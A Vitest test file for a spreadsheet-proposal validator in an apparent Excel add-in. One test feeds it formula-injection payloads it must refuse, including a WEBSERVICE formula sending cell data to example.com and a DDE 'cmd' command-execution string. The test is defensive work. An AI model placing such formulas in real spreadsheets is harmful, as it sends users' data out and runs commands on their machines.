import { describe, expect, it } from 'vitest';
import type { ArtifactResponseDto } from '@/shared/api/schemas';
import {
  artifactIdFromSpreadsheetResult,
  createExcelSpreadsheetProposal,
} from '@/features/excel-workbook/tools/spreadsheet-proposal/model/spreadsheet-proposal';

const ARTIFACT_ID = '8fd8f6d3-49c1-46bf-8ca9-3573e098c39e';

function artifact(
  content: unknown,
  overrides: Partial<ArtifactResponseDto> = {},
): ArtifactResponseDto {
  return {
    id: ARTIFACT_ID,
    type: 'spreadsheet',
    threadId: 'thread-1',
    userId: 'user-1',
    title: 'Department overview',
    currentVersionNumber: 2,
    versions: [
      {
        id: 'version-1',
        artifactId: ARTIFACT_ID,
        versionNumber: 1,
        content: JSON.stringify({
          format: 'spreadsheet-v1',
          columns: ['Old'],
          rows: [['value']],
        }),
        authorType: 'ASSISTANT',
        createdAt: '2026-11-29T10:00:00.000Z',
      },
      {
        id: 'version-2',
        artifactId: ARTIFACT_ID,
        versionNumber: 2,
        content: JSON.stringify(content),
        authorType: 'ASSISTANT',
        createdAt: '2026-11-29T10:01:00.000Z',
      },
    ],
    createdAt: '2026-11-29T10:00:00.000Z',
    updatedAt: '2026-11-29T10:01:00.000Z',
    ...overrides,
  };
}

describe('artifactIdFromSpreadsheetResult', () => {
  it('extracts only the artifact UUID from a successful tool result', () => {
    expect(
      artifactIdFromSpreadsheetResult(
        `Spreadsheet created successfully. Artifact ID: ${ARTIFACT_ID}, version: 2`,
      ),
    ).toBe(ARTIFACT_ID);
    expect(artifactIdFromSpreadsheetResult('Spreadsheet created')).toBeNull();
    expect(artifactIdFromSpreadsheetResult(undefined)).toBeNull();
  });
});

describe('createExcelSpreadsheetProposal', () => {
  it('projects the current artifact version into a bounded proposal', () => {
    const result = createExcelSpreadsheetProposal(
      artifact({
        format: 'spreadsheet-v1',
        columns: ['Name', 'Total', 'Formula', 'Status', 'Owner', 'Notes'],
        rows: Array.from({ length: 7 }, (_, index) => [
          `Department ${index + 1}`,
          index + 1,
          `=B${index + 2}*2`,
          'Ready',
          'Team',
          'Visible only outside the preview',
        ]),
      }),
      'thread-1',
    );

    expect(result.ok).toBe(true);
    if (!result.ok) return;
    expect(result.proposal).toMatchObject({
      artifactId: ARTIFACT_ID,
      version: 2,
      title: 'Department overview',
      shape: { dataRows: 7, columns: 6 },
      hasFormulas: true,
      preview: {
        columns: ['Name', 'Total', 'Formula', 'Status', 'Owner'],
        hiddenColumns: 1,
        hiddenRows: 2,
      },
    });
    expect(result.proposal.preview.rows).toHaveLength(5);
    expect(result.proposal.preview.rows[0]?.[2]).toBe('=B2*2');
    expect(result.proposal.content.columns).toHaveLength(6);
    expect(result.proposal.content.rows).toHaveLength(7);
    expect(result.proposal.content.rows[6]?.[5]).toBe(
      'Visible only outside the preview',
    );
  });

  it('retains the read snapshot provenance carried by the tool call', () => {
    const result = createExcelSpreadsheetProposal(
      artifact({
        format: 'spreadsheet-v1',
        columns: ['Name'],
        rows: [['Ayunis']],
      }),
      'thread-1',
      'snapshot-1',
    );

    expect(result).toMatchObject({
      ok: true,
      proposal: { sourceSnapshotId: 'snapshot-1' },
    });
  });

  it.each([
    '=WEBSERVICE("https://example.com/?d="&A2)',
    "=cmd|'/c calc'!A0",
    '=SUM([Book2.xlsx]Sheet1!A1:A2)',
    '=INDIRECT("A"&ROW())',
  ])(
    'refuses to propose a formula that leaves the worksheet: %s',
    (formula) => {
      const result = createExcelSpreadsheetProposal(
        artifact({
          format: 'spreadsheet-v1',
          columns: ['Value', 'Total'],
          rows: [[1, formula]],
        }),
        'thread-1',
      );

      expect(result).toEqual({ ok: false, reason: 'unsafe_formula' });
    },
  );

  it.each([
    ['wrong artifact type', { type: 'document' }],
    ['another thread', { threadId: 'thread-2' }],
    ['missing current version', { currentVersionNumber: 3 }],
  ] as const)('rejects %s', (_name, overrides) => {
    const result = createExcelSpreadsheetProposal(
      artifact(
        { format: 'spreadsheet-v1', columns: ['Name'], rows: [['Ayunis']] },
        overrides,
      ),
      'thread-1',
    );

    expect(result.ok).toBe(false);
  });

  it.each([
    { format: 'spreadsheet-v2', columns: ['Name'], rows: [['Ayunis']] },
    { format: 'spreadsheet-v1', columns: [], rows: [] },
    { format: 'spreadsheet-v1', columns: ['Name'], rows: [[{ bad: true }]] },
    {
      format: 'spreadsheet-v1',
      columns: ['Name', 'Total'],
      rows: [['Ayunis']],
    },
  ])('rejects malformed or unsupported spreadsheet content', (content) => {
    const result = createExcelSpreadsheetProposal(
      artifact(content),
      'thread-1',
    );

    expect(result.ok).toBe(false);
  });
});
